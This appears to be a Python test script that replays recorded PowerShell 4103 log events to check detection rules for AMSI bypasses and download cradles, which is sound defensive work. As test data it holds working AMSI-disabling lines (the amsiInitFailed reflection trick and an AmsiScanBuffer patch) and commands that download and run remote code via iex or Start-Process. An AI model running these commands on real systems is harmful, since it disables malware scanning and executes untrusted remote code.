"""Replay the PowerShell module-logging (4103) AMSI bypass and cradle mirrors."""

import argparse
from pathlib import Path

from advanced_negatives import lib
from windows_correlations import check_cases

WINPS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
PWSH = "C:\\Program Files\\PowerShell\\7\\pwsh.dll"
GET_DATE = 'CommandInvocation(Get-Date): "Get-Date"'


def context(host, command, name="Get-Date"):
    """A 4103 ContextInfo block as PowerShell writes it."""
    return (
        "        Severity = Informational\r\n"
        "        Host Name = ConsoleHost\r\n"
        f'        Host Application = "{host}" -NoProfile -Command "{command}"\r\n'
        f"        Command Name = {name}\r\n"
        "        Command Type = Cmdlet\r\n"
        "        Script Name = \r\n"
    )


def event(host, command, payload=GET_DATE):
    return {"ContextInfo": context(host, command), "Payload": payload}


# These strings are recorded event fields. Replay does not execute them.
AMSI_FIELD = (
    "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')"
    ".GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"
)
AMSI_PATCH = "$a=[K]::GetProcAddress($h,'AmsiScanBuffer'); [K]::VirtualProtect($a,6,64,[ref]0)"
CRADLE = "(New-Object Net.WebClient).DownloadString('http://198.51.100.7/a') | iex"

CASES = {
    "ps_module_win_susp_amsi_bypass": [
        ("field bypass on the Windows PowerShell command line", [event(WINPS, AMSI_FIELD)], 1),
        ("field bypass on the PowerShell 7 command line", [event(PWSH, AMSI_FIELD)], 1),
        ("patch bypass on the command line", [event(WINPS, AMSI_PATCH)], 1),
        (
            "patch through an Add-Type argument",
            [
                event(
                    WINPS,
                    "Get-Date",
                    'ParameterBinding(Add-Type): name="TypeDefinition"; '
                    'value="GetProcAddress(h, \\"AmsiScanBuffer\\"); VirtualProtect(a, 6, 64)"',
                )
            ],
            1,
        ),
        (
            "bypass passed to Invoke-Expression",
            [
                event(
                    WINPS,
                    "iex $s",
                    f'ParameterBinding(Invoke-Expression): name="Command"; value="{AMSI_FIELD}"',
                )
            ],
            1,
        ),
        ("AMSI name with no tamper call", [event(WINPS, "Get-Help AmsiUtils")], 0),
        ("ordinary command line", [event(PWSH, "Get-Date")], 0),
    ],
    "ps_module_win_susp_download_cradle": [
        ("WebClient piped to iex in Windows PowerShell", [event(WINPS, CRADLE)], 1),
        ("WebClient piped to iex in PowerShell 7", [event(PWSH, CRADLE)], 1),
        ("iwr piped to iex", [event(PWSH, "iwr https://198.51.100.7/a.ps1 | iex")], 1),
        (
            "iex around a download",
            [event(WINPS, "IEX (New-Object Net.WebClient).DownloadString('https://x.test/a')")],
            1,
        ),
        (
            "download then run on one line",
            [
                event(
                    WINPS,
                    "(New-Object Net.WebClient).DownloadFile('https://x.test/a.exe','a.exe'); "
                    "Start-Process a.exe",
                )
            ],
            1,
        ),
        (
            "cradle passed to Invoke-Expression",
            [
                event(
                    WINPS,
                    "iex $s",
                    'ParameterBinding(Invoke-Expression): name="Command"; '
                    'value="irm https://x.test/a | iex"',
                )
            ],
            1,
        ),
        ("local script piped to iex", [event(WINPS, "Get-Content .\\a.ps1 | iex")], 0),
        ("download without execution", [event(PWSH, "iwr https://x.test/a.zip -OutFile a.zip")], 0),
        (
            "URL and iex in different ContextInfo lines",
            [
                {
                    "ContextInfo": context(WINPS, "Write-Output https://x.test/a")
                    + "        Script Name = iex.ps1\r\n",
                    "Payload": GET_DATE,
                }
            ],
            0,
        ),
    ],
}


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--engine", required=True, type=Path)
    engine = parser.parse_args().engine.resolve()
    rules = {artifact.path.stem: artifact for artifact in lib.load_all_artifacts()}
    for rule, cases in CASES.items():
        artifact = rules[rule]
        negatives = [
            (entry["reason"], [entry["fields"]], 0)
            for entry in artifact.meta["rustinel"]["negatives"]
        ]
        check_cases(engine, artifact, cases + negatives)


if __name__ == "__main__":
    main()
